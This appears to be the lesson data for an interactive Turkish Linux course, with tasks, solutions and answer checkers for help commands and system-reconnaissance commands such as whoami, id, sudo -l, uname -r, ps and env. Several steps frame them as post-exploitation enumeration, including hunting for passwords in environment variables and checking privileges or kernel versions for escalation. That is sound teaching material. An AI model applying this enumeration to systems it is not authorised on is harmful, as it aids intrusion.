              { t: 'Boyutları okunur biçimde yazar: 5.0M', ok: true, why: 'human-readable demek: 5242880 yerine 5.0M. total satırı da böyle yazılır. -l olmadan boyut görünmediği için ls -h tek başına bir şey değiştirmez.' }] },
          { id: 'hel-apropos', banner: 'images/miknatis.jpg',
            alt: { task: 'Dosya kopyalayan komutun adını unuttun. Man açıklamalarında arayarak bul.', hint: 'Kopyalamanın İngilizcesiyle ara.', solution: 'apropos copy',
            why: 'cp (1): "copy files and directories".',
            check: c => searched(c) && /^cp \(1\)/m.test(c.out),
            wrong: c => aproposHint(c, 'Sonuçlarda kopyalama komutu yok. İngilizce fiili dene.') },
            teach: '<p>Komutun adını bilmiyorsan man işe yaramaz. Her man sayfasının tek satırlık bir açıklaması vardır. <code>apropos &lt;kelime&gt;</code> kelimeyi sayfa adlarında ve bu açıklamalarda arar. Açıklamalar İngilizce olduğu için İngilizce ara.</p><p>Birden çok kelime yazarsan herhangi biri geçen sayfalar gelir. <code>-a</code> eklersen yalnızca hepsi geçenler kalır.</p>',
            task: 'Kullanıcı parolasını değiştiren komutun adını bilmiyorsun. apropos ile bul.',
            hint: 'Parolanın İngilizcesiyle ara.', solution: 'apropos password',
            why: 'passwd (1): "change user password". Aynı aramayı man -k password ile de yapabilirsin. Gerçek sistemde hiçbir arama sonuç vermiyorsa man dizini henüz oluşmamıştır: sudo mandb.',
            check: c => searched(c) && /^passwd \(1\)/m.test(c.out),
            wrong: c => aproposHint(c, 'Sonuçlarda parola değiştiren komut yok. Daha doğrudan bir İngilizce kelime dene.') },
          { id: 'hel-section', banner: 'images/radyo.jpg',
            alt: { task: 'crontab adında hem bir komut hem bir dosya biçimi var. Dosya biçimini anlatan sayfayı aç.', hint: 'Dosya biçimlerinin bölüm numarası 5.', solution: 'man 5 crontab',
            why: 'man crontab 1. bölümü, yani komutu açardı. Numara hangisini istediğini belirtir.',
            check: c => c.ran.some(x => x.name === 'man' && (x.page || x.out).includes('tables for driving cron')),
            wrong: c => sectionHint(c, 'crontab') },
            teach: '<p><code>apropos password</code> sonucunda <code>passwd</code> iki kez çıkar: <code>passwd (1)</code> ve <code>passwd (5)</code>. Parantezdeki sayı man bölümüdür. En çok bu üçü işine yarar:</p><table><tr><td>1</td><td>Kullanıcı komutları</td></tr><tr><td>5</td><td>Dosya biçimleri</td></tr><tr><td>8</td><td>Sistem yönetimi komutları</td></tr></table><p>Bölümü seçmek için sayıyı araya yaz: <code>man &lt;bölüm&gt; &lt;ad&gt;</code>. Sayı yazmazsan ilk bulunan sayfa açılır. Bir adın hangi bölümlerde olduğunu <code>whatis &lt;ad&gt;</code> gösterir.</p>',
            task: '/etc/passwd dosyasının biçimini anlatan man sayfasını aç.',
            hint: 'Dosya biçimleri 5. bölümde.', solution: 'man 5 passwd',
            why: 'Yalnızca man passwd yazsaydın 1. bölümdeki komut açılırdı. Belgelerde sudoers(5) gibi yazımlar görürsün, parantezdeki sayı yine bölümdür.',
            check: c => c.ran.some(x => x.name === 'man' && (x.page || x.out).includes('seven')),
            wrong: c => sectionHint(c, 'passwd') },
          { id: 'hel-choose', banner: 'images/ekmek.jpg',
            alt: { question: 'Sıkıştırılmış dosya açman gerekiyor ama hangi komutun yaptığını bilmiyorsun. Nereden başlarsın?', options: [
              { t: 'man <komut>', why: 'Bunun için komutun adını bilmen gerekir.' },
              { t: 'apropos compress', ok: true, why: 'apropos adı değil, açıklamayı arar. Komutu bulunca --help veya man ile devam edersin.' },
              { t: '<komut> --help', why: 'Seçenek hatırlamak için iyidir ama burada eksik olan komutun kendisi.' }] },
            teach: '<p>Başkasının yazdığı uzun bir komutu anlaman gerektiğinde <b>explainshell.com</b> işe yarar. Komutu yapıştırırsın, site onu parçalara ayırır ve her parçayı man sayfasından açıklar. Sendeki sürüm farklı olabilir, son sözü kendi sistemindeki man söyler.</p><p>İçinde parola, IP adresi veya müşteri bilgisi olan komutları böyle sitelere yapıştırma.</p>',
            question: 'Bir aracın adını biliyorsun, yalnızca tek bir seçeneğini unuttun. En hızlı yol hangisi?',
            options: [
              { t: 'apropos <araç>', why: 'apropos adını bilmediğin komutu bulur, seçenekleri göstermez. Burada adı zaten biliyorsun.' },
              { t: 'man <araç>', why: 'Seçenek orada da yazar ama uzun sayfayı açıp araman gerekir. Daha kısa bir yol var.' },
              { t: '<araç> --help', ok: true, why: 'Kısa özet yeter, ayrıntı gerekirse man\'e geçersin. cd gibi yerleşik komutlarda help cd aynı işi görür. Komutun yerleşik olup olmadığını type cd söyler.' },
              { t: 'Seçenekleri tek tek denemek', why: 'Riskli: bazı seçenekler veri siler veya ayar değiştirir.' }] },
          { id: 'pra-helpway', practice: true, question: 'Durumu doğru yardım yoluyla eşleştir.',
            pairs: [['apropos disk', 'Komutun adını bilmiyorsun'], ['ls --help', 'Tek bir seçeneği hatırlamak istiyorsun'], ['man ls', 'Ayrıntılı açıklama okumak istiyorsun'], ['man 5 passwd', 'Bir dosyanın biçimini öğrenmek istiyorsun'], ['help cd', 'bash\'in yerleşik bir komutuna bakıyorsun']],
            why: 'Sıra çoğu zaman şöyledir: adı bulmak için apropos, hızlı bakış için --help, ayrıntı için man. Yerleşik komutların man sayfası olmadığı için onlara help ile bakarsın.' },
          { id: 'pra-grephelp', practice: true, task: 'ls komutunun yardımında yalnızca "reverse" geçen satırı göster.',
            hint: 'Yardım çıktısını pipe ile grep\'e gönder.', solution: 'ls --help | grep reverse',
            why: '-r, --reverse: sıralamayı ters çevirir. Uzun yardım metinlerinde aradığını bulmanın en hızlı yolu budur. Kelimenin büyük küçük harfinden emin değilsen grep -i kullan.',
            check: c => c.used('grep') && c.arg('ls', '--help') && c.out.includes('-r, --reverse') && c.out.trim().split('\n').every(x => /reverse/i.test(x)),
            wrong: c => {
              const l = c.line.trim(), g = (/\|\s*grep\b\s*(.*)/.exec(l) || [])[1];
              if (/[−–—]/.test(l)) return 'Bu, eksi işareti değil uzun çizgi. Klavyedeki - tuşuna iki kez bas.';
              if (/>\s*grep\b/.test(l)) return '> çıktıyı grep adında bir dosyaya yazar. Komuta göndermek için pipe kullan: |';
              if (/\|\|/.test(l)) return '|| "ilki başarısız olursa ikincisini çalıştır" demektir. Pipe tek çizgidir: |';
              if (/^grep\b.*\bls\b/.test(l)) return 'Sıra ters. Önce metni üreten komut, sonra | ve grep.';
              if (c.used('man')) return 'Kılavuzda / ile de arayabilirsin. Burada --help çıktısını pipe ile süz.';
              if (/^help\s+ls\b/.test(l)) return 'help yalnızca bash\'in yerleşik komutlarını anlatır. ls ayrı bir program, yardımı --help ile gelir.';
              if (/^ls\s+-h(elp)?\b/.test(l)) return 'ls\'te -h yardım değil, boyutları okunur yazma seçeneği. Yardım için iki tireli uzun yazımı kullan.';
              if (/^(?!ls\b)\w+\s+--help/.test(l)) return 'Bu başka bir komutun yardımı. Görev ls\'in yardımını istiyor.';
              if (!c.arg('ls', '--help')) return /^ls\b/.test(l) && g !== undefined ? 'grep, ls\'in listelediği dosya adlarında aradı. Önce ls\'e yardımını yazdır.' : 'İki adım var: ls\'in yardımını yazdır, sonra o metni grep ile süz.';
              if (/\bgrep\b/.test(l) && g === undefined) return 'Araya | koymadan grep ayrı bir komut olmaz, ls\'in parçası sayılır.';
              if (g === undefined) return 'Yardım metni geldi. Şimdi yalnızca aradığın satır kalacak şekilde grep ile süz.';
              if (!g) return 'grep neyi arayacağını bilmiyor. Ardından kelimeyi yaz.';
              if (/^["']?-/.test(g) && c.err) return 'grep, tire ile başlayan sözü kendi seçeneği sayar. Tiresiz olarak kelimeyi ara.';
              if (/^-\w*c/.test(g)) return '-c satırı değil, kaç satır eşleştiğini yazar. Onu kaldır.';
              if (/^-\w*v/.test(g)) return '-v eşleşmeyen satırları gösterir. Onu kaldır.';
              if (/^reverse\s+\w/.test(g)) return 'grep ilk kelimeyi arar, sonrakini dosya adı sanır. Tek kelime yaz.';
              if (/^["']?reverse/i.test(g) && !c.out) return 'grep büyük ve küçük harfi ayırır. Kelimeyi küçük harfle yaz ya da -i ekle.';
              return c.out ? 'Fazladan satır geldi. Yalnızca "reverse" kelimesini ara.' : 'Hiçbir satır eşleşmedi. Kelimenin yazımını kontrol et: reverse.';
            } },
          { id: 'pra-newest', practice: true, setup: ['cd'], task: 'Home dizinini, en son değişen en üstte olacak şekilde ayrıntılı listele. Seçeneği kendin bul.',
            hint: 'Yardım çıktısında "time" kelimesini ara, -l ile birleştir.', solution: 'ls -lt',
            why: 'notlar.txt en üstte. Bir sistemde yakın zamanda neyin değiştiğini görmek için sık kullanılır.',
            check: c => c.used('ls') && !c.used('sort') && c.flag('ls', 'l') && (c.flag('ls', 't') || c.arg('ls', '--sort=time')) && !c.flag('ls', 'r') && !c.arg('ls', '--reverse') && c.shows('notlar.txt'),
            wrong: c => {
              const l = c.line.trim(), t = c.flag('ls', 't') || c.arg('ls', '--sort=time'), long = c.flag('ls', 'l');
              if (/[−–—]/.test(l)) return 'Bu, eksi işareti değil uzun çizgi. Klavyedeki - tuşunu kullan.';
              if (c.arg('ls', '--help') || /^man\s+ls\b/.test(l)) return 'Doğru yerdesin. "time" geçen satıra bak.';
              if (c.used('sort')) return 'sort satırları harf sırasına dizer, tarihe bakmaz. ls\'in zamana göre sıralayan kendi seçeneği var.';
              if (t && (c.flag('ls', 'r') || c.arg('ls', '--reverse'))) return 'Zamana göre sıraladın ama -r sırayı ters çevirdi.';
              if (t && long && /\|/.test(l)) return 'Sıra doğru ama çıktıyı fazla kestin. İlk satır yalnızca toplamı yazar.';
              if (t && long) return 'Seçenekler doğru ama başka bir dizini listeledin. Home dizininde çalıştır.';
              if (t) return 'Sıra doğru. Tarihleri de görmek için -l ekle.';
              if (/^ls\s+(-l\s+)?l?t\b/.test(l)) return 'Tire olmadan yazınca ls bunu dosya adı sanır. Seçeneğin başına - koy.';
              if (/--sort(\s|$)/.test(l)) return '--sort değerini eşittir ile alır: --sort=KELİME.';
              if (/--sort=/.test(l) && c.err) return 'Hata geçerli kelimeleri sıraladı. Zaman anlamına geleni seç.';
              if (/--time/.test(l)) return '--time hangi tarihe bakılacağını seçer. Sıralayan seçenek başka, yardımda "sort by time" yazar.';
              if (/^ls\s+-\w*T/.test(l)) return 'Linux seçeneklerde de büyük ve küçük harfi ayırır. Küçük harflisini dene.';
              if (c.flag('ls', 'S')) return '-S boyuta göre sıralar. Zamana göre sıralayan seçeneği bul.';
              if (long) return 'Ayrıntılar var ama sıralama zamana göre değil.';
              return 'ls\'in iki seçeneğine ihtiyacın var: biri ayrıntı, biri zamana göre sıra. ls --help ikisini de anlatır.';
            } },
          { id: 'pra-mkdir', practice: true, task: 'Yeni dizin oluşturan komutun adını bilmiyorsun. Bul.',
            hint: 'Man açıklamalarında arayan komutu kullan. "Dizinler" kelimesinin İngilizcesini ver.', solution: 'apropos directories',
            why: 'mkdir (1): "make directories". 3. bölümde çok kullanacaksın.',
            check: c => searched(c) && /^mkdir \(1\)/m.test(c.out),
            wrong: c => {
              const l = c.line.trim();
              if (/^(type\s+|which\s+)?mkdir\b/.test(l)) return 'Adı zaten biliyormuşsun. Burada adı bilmediğini varsay ve açıklamalarda ara.';
              if (searched(c) && /\bfolders?\b/i.test(l)) return 'Man açıklamalarında klasör için folder değil, directory kelimesi geçer.';
              if (searched(c) && /\bdirectory\b/.test(l) && !c.err) return 'Çok yakın. Açıklamada kelimenin çoğulu geçiyor.';
              return aproposHint(c, 'Sonuçlarda dizin oluşturan komut yok. "Dizinler" kelimesinin İngilizcesini dene.');
            } },
          { id: 'pra-readerr', practice: true, question: 'Bu hatadan sonra en iyi adım hangisi?', output: '$ ls -y\nls: invalid option -- \'y\'\nTry \'ls --help\' for more information.',
            options: [
              { t: 'Komutu sudo ile yeniden çalıştırmak', why: 'Sorun yetki değil. sudo ile de aynı hatayı alırsın.' },
              { t: 'ls --help ile doğru seçeneği aramak', ok: true, why: 'Hatanın ilk satırı sorunu (geçersiz seçenek), ikinci satırı sonraki adımı söylüyor.' },
              { t: 'ls paketini kaldırıp yeniden kurmak', why: 'ls çalışıyor, yalnızca -y diye bir seçeneği yok.' }] }
        ]
      },
      {
        id: 'system-information', title: 'Sistemi Tanımak', kind: 'interactive',
        end: LAB.fig('sistem-son', 1520, 560, { labels: [['Kim', 'whoami, id', 290], ['Makine', 'uname, hostname', 548], ['Process', 'ps', 986], ['Disk', 'lsblk', 1220]] }),
        steps: [
          { id: 'sys-whoami', banner: 'images/aynalar.jpg',
            alt: { machine: 'depo', task: 'Başka bir sunucuda shell açtın. Burada hangi kullanıcısın?', hint: 'Önceki makinede de ilk bunu sormuştun.', solution: 'whoami',
            why: 'svc-web. Ad gerçek bir kişiyi değil, web servisi için açılmış bir hesabı düşündürüyor. Bir web uygulamasındaki açıktan girenler çoğu zaman böyle bir hesapla karşılaşır.',
            check: c => askedMe(c, 'svc-web'), wrong: whoamiHint },
            teach: '<p>Yeni bir sistemde birkaç soru sorarsın: Kimim? Hangi makinedeyim? Burada ne çalışıyor? Ortamı böyle tanımaya <b>situational awareness</b> denir. Bu ünite o soruların komutlarını öğretir.</p><p>İlki "kimim?" olur, çünkü neye erişebileceğini kullanıcın belirler. Sızma testinde bir açıktan shell elde edince kısıtlı bir servis hesabına da düşebilirsin, root\'a da.</p><p><code>whoami</code> geçerli kullanıcının adını yazar. Windows\'ta da vardır.</p>',
            task: 'Hangi kullanıcıyla çalıştığını öğren.',
            hint: 'Anlatımdaki komut, İngilizce "who am I" sorusunun bitişik ve küçük harfli halidir.', solution: 'whoami',
            why: 'ogrenci, yani sıradan bir kullanıcı. Prompt ve $USER da bu adı gösterir ama ikisi de değiştirilebilir, whoami sisteme sorar. Sıradaki soru: bu hesap neler yapabiliyor?',
            check: c => askedMe(c, 'ogrenci'), wrong: whoamiHint },
          { id: 'sys-id', banner: 'images/pasaport.jpg',
            alt: { question: 'Bu kullanıcı hakkında hangisi doğru?', output: 'uid=1004(mert) gid=1004(mert) groups=1004(mert),4(adm)', options: [
              { t: 'sudo ile root komutu çalıştırabilir', why: 'Bunun için genellikle sudo grubu gerekir, listede yok.' },
              { t: 'root kullanıcısıdır', why: 'root\'un uid değeri 0\'dır.' },
              { t: '/var/log altındaki birçok log\'u okuyabilir', ok: true, why: 'adm grubu Debian ailesinde log okumak için kullanılır.' }] },
            teach: '<p><code>id</code> kullanıcı numaranı (uid), ana grubunu (gid) ve bütün gruplarını gösterir. Linux yetkiye adına göre değil, bu numaralara göre karar verir. Bazı gruplar tek başına çok şey söyler:</p><ul><li><code>sudo</code>: komutların bir kısmını veya hepsini root olarak çalıştırabilir.</li><li><code>adm</code>: <code>/var/log</code> altındaki log\'ları okuyabilir, içlerinde hassas bilgi olabilir.</li><li><code>docker</code>: container üzerinden root yetkisine ulaşabilir.</li></ul><p>Sızma testinde bu listede yetki yükseltme yolu, sistem yönetiminde gereksiz üyelik aranır.</p>',
            task: 'Grup üyeliklerini göster ve standart olmayan grubu bul.',
            hint: 'İki harfli komut. Çıktıda, sisteminkilere (1000\'den küçük) ve senin adına benzemeyen gruba bak.', solution: 'id',
            why: '1337(yedekleme) standart değil: 1000\'den küçük numaralar sisteme ayrılmıştır, bunu biri sonradan oluşturmuş. İncelemede "bu grup neye erişebiliyor?" diye sorarsın. Ubuntu\'da görebileceğin cdrom, plugdev, lpadmin gibi gruplar ise olağandır.',
            check: c => c.shows('yedekleme') || c.shows('1337') && c.out.includes('yedekleme'),
            wrong: idHint },
          { id: 'sys-who', banner: 'images/han.jpg',
            alt: { question: 'Saat 03:20 ve bakım planlanmamış. Bu çıktıda önce neyi araştırırsın?', output: '$ who\nogrenci  pts/0        2026-11-04 03:18 (10.10.14.5)\nyedek    pts/1        2026-11-04 03:02 (185.220.101.7)', options: [
              { t: 'ogrenci hesabının pts/0 üzerinden bağlı olmasını', why: 'Bu sensin. pts, ağdan ya da pencereden açılan her terminal için olağandır.' },
              { t: 'yedek hesabının dış bir adresten bağlanmasını', ok: true, why: 'Beklenmeyen saat, iç ağdan olmayan bir adres. Hesabın sahibine sorulur ve log\'lara bakılır.' },
              { t: 'İki hesabın aynı anda bağlı olmasını', why: 'Linux çok kullanıcılıdır, bu tek başına sorun değil.' }] },
            teach: '<p><code>whoami</code> seni, <code>who</code> ise o an oturum açmış herkesi gösterir. Sunuculara çoğunlukla SSH ile uzaktan bağlanılır, bu yüzden aynı anda içeride birkaç kişi olabilir. Her satır bir oturumdur, soldan sağa okunur:</p><ul><li><strong>Kullanıcı</strong>: hangi hesapla girilmiş.</li><li><strong>Terminal</strong>: <code>pts/0</code> gibi. SSH ile açılan her oturum ayrı bir numara alır.</li><li><strong>Zaman</strong>: oturumun açıldığı tarih ve saat.</li><li><strong>Adres</strong>: parantez içinde, bağlantının geldiği yer.</li></ul>',
            task: 'Makinede senden başka kim var? Hangi adresten bağlanmış?',
            hint: 'İngilizce "kim": whoami\'nin ilk üç harfi. Çıktıda senin olmayan satırın sonuna bak.', solution: 'who',
            why: 'ayse, 10.10.14.9 adresinden bağlı. Sızma testinde bu, makineyi kimin kullandığını gösterir. Yönetici ise yeniden başlatmadan önce bakar, tanımadığı hesabı ya da adresi araştırır.',
            check: c => c.used('who') && c.shows('10.10.14.9'),
            wrong: whoHint },
          { id: 'sys-sudol', banner: 'images/saray.jpg',
            alt: { question: 'Bu kullanıcı neyi root olarak yapabilir?', output: '$ sudo -l\nUser mert may run the following commands on web01:\n    (root) NOPASSWD: /usr/bin/systemctl restart nginx', options: [
              { t: 'Yalnızca nginx\'i yeniden başlatabilir', ok: true, why: 'Listede tek bir komut var, seçenekleriyle birlikte yazılmış. Gereken kadar yetki vermenin doğru yolu bu.' },
              { t: 'Bütün servisleri yeniden başlatabilir', why: 'Kural restart nginx ile bitiyor. Başka servis adı kabul edilmez.' },
              { t: 'Parolasını yazarak her komutu çalıştırabilir', why: 'Bunun için (ALL : ALL) ALL yazması gerekirdi. NOPASSWD ise parola sorulmayacağını söyler.' }] },
            teach: '<p><code>sudo</code> (superuser do), root olarak giriş yapmadan tek bir komutu root yetkisiyle çalıştırır. <code>sudo -l</code> bu hesaba hangi komutlar için izin verildiğini listeler:</p><ul><li><code>(root)</code>: kimin yetkisiyle. <code>(ALL : ALL)</code> ise root dahil herkes demektir.</li><li><code>NOPASSWD</code>: parola sorulmaz.</li><li>Satırın sonu: izin verilen komut. <code>ALL</code> yazıyorsa her komut.</li></ul><p>Doğrusu <strong>en az yetki</strong> ilkesidir: tam yetki değil, yalnızca gereken komut verilir.</p>',
            task: 'Bu hesap neleri root olarak çalıştırabiliyor? Listele.',
            hint: 'sudo komutuna İngilizce "list" kelimesinin ilk harfini seçenek olarak ver.', solution: 'sudo -l',
            why: '(ALL : ALL) NOPASSWD: ALL, yani her şeyi parolasız çalıştırabiliyor. Bu hesabı ele geçiren kişi root olmuş sayılır. Sızma testinde yetki yükseltme yolu, yönetici için ise daraltılacak bir izindir.',
            check: c => c.used('sudo') && (c.shows('may run the following') || c.shows('(ALL : ALL)')),
            wrong: sudolHint },
          { id: 'sys-host', banner: 'images/istasyon.jpg',
            alt: { question: 'Test sunucusunda bir dosyayı silmek üzeresin. Önce makineyi kontrol ettin. Ne yaparsın?', output: '$ hostname\ndb-prod', options: [
              { t: 'Dururum, burası beklediğim makine değil', ok: true, why: 'prod, production yani gerçek kullanıcıların çalıştığı ortam demektir. Komut test sunucusunda çalışmalıydı.' },
              { t: 'Devam ederim, hostname yalnızca kullanıcı adını yazar', why: 'Kullanıcı adını whoami yazar. hostname, üzerinde çalıştığın makinenin adını verir.' },
              { t: 'Devam ederim, komutlar her makinede aynı işi yapar', why: 'Komut aynıdır ama silinen dosya üzerinde olduğun makineden gider.' }] },
            teach: '<p><code>hostname</code>, giriş yaptığın bilgisayarın adını yazar. Bu adı prompt\'tan da tanıyorsun: <code>mert@web01:~$</code> satırında <code>@</code> işaretinden sonraki kısım. Komutla sormak şu durumlarda gerekir:</p><ul><li><strong>Prompt sadeyse:</strong> Sızma testinde açılan shell yalnızca <code>$</code> gösterebilir, makine adı görünmez.</li><li><strong>Birden çok sunucudaysan:</strong> Terminaller birbirine benzer. Önce ada bakmak, komutu yanlış makinede çalıştırmanı önler.</li></ul><p>Aynı komut makinenin adını değiştirebilir de, bunun için root yetkisi gerekir.</p>',
            task: 'Makinenin adını öğren.',
            hint: 'Aradığın bilginin İngilizcesi: host (makine) ve name (ad), bitişik.', solution: 'hostname',
            why: 'Makinenin adı atolye. Adlar ipucu da verir: web01 ya da db-prod gibi isimler makinenin görevini anlatır.',
            check: c => c.used('hostname', 'uname', 'cat', 'echo', 'printenv', 'env') && c.shows('atolye'),
            wrong: hostHint },
          { id: 'sys-uname', banner: 'images/denizalti.jpg',
            alt: { task: 'Bu sunucuya bir izleme aracı kuracaksın. İndirme sayfasında x86_64 ve aarch64 sürümleri var. Hangisini indireceksin? Mimariyi uname ile öğren.', hint: 'uname --help listesinde "machine hardware name" geçen satıra bak.', solution: 'uname -m',
            why: 'x86_64, yani 64 bit Intel/AMD. aarch64 ise 64 bit ARM içindir. Yanlış mimari için derlenmiş bir program bu makinede çalışmaz.',
            check: c => c.used('uname') && c.shows('x86_64'),
            wrong: c => unameHint(c, 'print the machine hardware name') },
            teach: '<p><code>uname</code> işletim sistemini ve donanımı tanıtır. Seçeneksiz çalışınca yalnızca <code>Linux</code> yazar. <code>uname -a</code> ise hepsini tek satırda, hep aynı sırayla verir:</p><ul><li>kernel adı ve makinenin adı</li><li><strong>kernel release</strong> (çalışan kernel\'ın sürümü) ve <strong>kernel version</strong> (ne zaman, nasıl derlendiği)</li><li>işlemci mimarisi ve işletim sistemi</li></ul><p>Her parçanın kendi seçeneği vardır. Sızma testinde bilinen açıklar release ile araştırılır.</p>',
            task: 'Sızma testi raporuna bu sunucunun kernel release\'i yazılacak. Seçeneği --help ile bul.',
            hint: 'uname --help listesinde "print the kernel release" yazan satıra bak.', solution: 'uname -r',
            why: '6.1.0-18-amd64. -r yalnızca bunu verir, uname -a satırında ise üçüncü sıradadır. Sızma testi yapan bu değerle bilinen açıkları araştırır, yönetici güncelleme gerekip gerekmediğine bakar.',
            check: c => c.shows('6.1.0-18-amd64') && !c.used('ls'),
            wrong: c => unameHint(c, 'print the kernel release') },
          { id: 'sys-kernelver', banner: 'images/kilit.jpg',
            alt: { question: 'Güvenlik duyurusunda "düzeltme 5.15.0-94 ile geldi" yazıyor. Yönettiğin sunucuda bu çıktı var. Durum ne?', output: '$ uname -r\n5.15.0-91-generic', options: [
              { t: 'Düzeltme bu sunucuda yok, kernel güncellenmeli', ok: true, why: 'Sürüm aynı ama derleme numarası 91, yani 94\'ten eski. Yönetici olarak güncellemeyi planlarsın.' },
              { t: 'Sorun yok, ikisi de 5.15.0', why: 'Baştaki sürüm aynı kalabilir. Düzeltmenin gelip gelmediğini ortadaki derleme numarası söyler.' },
              { t: 'Sorun yok, sonunda generic yazıyor', why: 'generic yalnızca kernel\'ın türüdür, standart Ubuntu kernel\'ı demektir. Düzeltme hakkında bilgi vermez.' }] },
            teach: '<p>Az önceki <code>6.1.0-18-amd64</code> üç parçadır:</p><table><tr><td><code>6.1.0</code></td><td>Kernel sürümü</td></tr><tr><td><code>18</code></td><td>Dağıtımın derleme numarası, düzeltme geldikçe artar</td></tr><tr><td><code>amd64</code></td><td>Mimari (Ubuntu\'da burada <code>generic</code> gibi bir tür yazar)</td></tr></table><p>Eski kernel, yetki yükseltmeye yarayan bir açık taşıyabilir. Bu yüzden güncel tutulur, sızma testinde de release\'i aranır. Ama sürüm yetmez, düzeltme yeni derlemeyle gelmiş olabilir.</p>',
            question: 'İzinli bir testte sunucunun release\'i 5.4.0-42-generic çıktı. Aramada ilk sonuç "Linux 5.4" için bir exploit. Sıradaki doğru adım ne?',
            options: [
              { t: 'Sürüm tuttuğu için rapora kesin açık olarak yazmak', why: 'Düzeltme bu derlemede olabilir. Doğrulamadan kesin yazılmaz.' },
              { t: 'Ubuntu\'nun duyurusunda düzeltmenin hangi derlemeyle geldiğine bakmak', ok: true, why: 'Düzeltme 42\'den sonraki bir derlemeyle geldiyse sunucu büyük olasılıkla etkilenir ve bulgu rapora bu kanıtla girer.' },
              { t: 'Exploit\'i indirip sunucuda hemen denemek', why: 'Kernel exploit\'i sistemi çökertebilir. Test izinli olsa bile önce doğrulanır ve ekiple konuşulur.' }] },
          { id: 'sys-pwd', banner: 'images/yuva.jpg', clean: true, setup: ['cd /var/www/html', 'sudo -u www-data bash', "PS1='$ '"],
            alt: { setup: ["PS1='$ '"], task: 'Bir arızayı araştırıyorsun, loglar /var/log içinde. O dizine geç ve doğru yerde olduğunu pwd ile doğrula.', hint: 'Önce cd, sonra pwd. Ayrı ayrı yazabilir veya && ile bağlayabilirsin.', solution: 'cd /var/log && pwd',
            why: '&& ikinci komutu yalnızca ilki başarılıysa çalıştırır. cd başarısız olsaydı pwd hiç çalışmazdı.',
            check: c => c.used('pwd') && c.shell.cwd === '/var/log' && c.out.includes('/var/log'),
            wrong: c => c.shell.cwd === '/var/log' ? c.used('pwd') ? 'pwd cd\'den önce çalıştı, eski yeri yazdı. Bir kez daha pwd yaz.' : 'Doğru dizindesin. Şimdi pwd ile doğrula.' : c.used('cd') ? cdHint(c) : c.used('pwd') ? `Şu an ${c.shell.cwd} dizinindesin. Önce /var/log dizinine geç.` : pwdHint(c) },
            teach: '<p>Sistemde gezinmeden önce nerede olduğunu bilmen gerekir. <code>pwd</code> (print working directory) bulunduğun dizinin tam yolunu yazar. Şu durumlarda işine yarar:</p><ul><li>Prompt sadeyse ve dizini göstermiyorsa</li><li>Göreli yol kullanacaksan, çünkü yol bulunduğun yerden başlar</li><li>Rapora bir dosyanın tam yerini yazacaksan</li></ul><p>Yeni açtığın bir shell\'de <code>whoami</code> ve <code>hostname</code> ile birlikte ilk sorulardan biridir.</p>',
            task: 'Sızma testinde bir web sunucusunda shell açtın, prompt yalnızca $. Hangi dizindesin?',
            hint: 'Anlatımdaki üç harfli komutu tek başına yaz.', solution: 'pwd',
            why: '/var/www/html, Debian\'da web sitesinin dosyalarının durduğu yerdir. Shell\'i web sunucusu açtığı için onun dizininde başladın.',
            check: c => !c.used('cd') && c.shows('/var/www/html') && (c.used('pwd') || /\$\{?PWD|printenv\s+PWD/.test(c.line)),
            wrong: c => pwdHint(c) },
          { id: 'sys-ps', banner: 'images/tiyatro.jpg', clean: true,
            alt: { question: 'Bir web sunucusu birden yavaşladı. ps aux çıktısında hangi satırı önce incelersin?', output: 'USER       PID %CPU %MEM TTY  STAT COMMAND\nroot       688  0.0  0.1 ?    Ss   sshd: /usr/sbin/sshd -D\nwww-data   902  0.3  0.4 ?    S    nginx: worker process\nwww-data  3120 98.7  2.1 ?    R    /tmp/.x/kworkerd', options: [
              { t: 'pid 688: sshd root olarak çalışıyor', why: 'SSH servisinin root olarak çalışması olağan, işlemciyi de kullanmıyor.' },
              { t: 'pid 902: nginx\'in kullanıcısı www-data', why: 'Web sunucusunun düşük yetkili bir kullanıcıyla çalışması beklenen durum.' },
              { t: 'pid 3120: /tmp içinden çalışan kworkerd', ok: true, why: 'İşlemcinin neredeyse tamamını kullanıyor ve gizli bir dizinden çalışıyor. Servisler /tmp\'den çalışmaz. www-data olması, web sitesinden girilmiş olabileceğini düşündürür.' }] },
            teach: '<p>Çalışan her programa <b>process</b> denir, her birinin bir numarası (PID) vardır. <code>ps</code> yalnızca bu terminaldekileri gösterir, <code>ps aux</code> hepsini:</p><ul><li><code>a</code>: başka kullanıcıların process\'leri</li><li><code>u</code>: kullanıcı, işlemci ve bellek bilgisi</li><li><code>x</code>: terminale bağlı olmayanlar, TTY sütununda <code>?</code> yazar</li></ul><p>Servisler (daemon) arka planda böyle çalışır. Adları sık sık d ile biter: sshd, systemd.</p>',
            task: 'Sunucu yeniden başlatıldı. Web sunucusu nginx çalışıyor mu, hangi kullanıcıyla? Listede bul.',
            hint: 'ps\'ten sonra üç harfi tire koymadan yaz. Liste uzunsa | grep nginx ile süz.', solution: 'ps aux | grep nginx',
            why: 'Çalışıyor. Ana process root, siteye gelen istekleri karşılayan worker ise www-data. Böylece sitedeki bir açıktan giren kişi root değil, düşük yetkili www-data olur.',
            check: c => c.used('ps') && /^www-data\s.*nginx/m.test(c.out),
            wrong: c => psHint(c) },
          { id: 'sys-env', banner: 'images/kamp.jpg', clean: true, setup: ['sudo -u www-data bash', 'cd /var/www/html', 'export APP_ENV=production', 'export DB_USER=app', 'export DB_PASSWORD=Kis-2026'],
            alt: { setup: [], task: 'Bir betik Türkçe harfleri bozuk yazıyor. Oturumun dil ve karakter ayarını (LANG) ortam değişkenlerinden öğren.', hint: 'env çıktısını grep ile süzebilirsin.', solution: 'env | grep LANG',
            why: 'en_US.UTF-8: dil İngilizce, karakter kodlaması UTF-8. UTF-8 Türkçe harfleri destekler, yani sorun oturumda değil betiğin kendisinde aranır.',
            check: c => c.used('env', 'printenv', 'echo', 'export') && c.shows('en_US.UTF-8'),
            wrong: c => envHint(c, 'LANG') },
            teach: '<p>Her process, ad=değer çiftlerinden oluşan <b>ortam değişkenleriyle</b> başlar. <code>env</code> bunları listeler:</p><ul><li><code>HOME</code>: home dizini, <code>SHELL</code>: varsayılan shell</li><li><code>PATH</code>: komutların arandığı dizinler</li><li><code>LANG</code>: dil ve karakter kodlaması</li></ul><p>Uygulamalara parola ve API anahtarı da çoğu zaman böyle verilir. Sızma testinde bu yüzden bakılır.</p>',
            task: 'Sızma testinde web uygulamasının shell\'indesin. Ortam değişkenlerinde bir parola var mı? Bul.',
            hint: 'Listenin tamamına bak veya env | grep PASS ile süz.', solution: 'env',
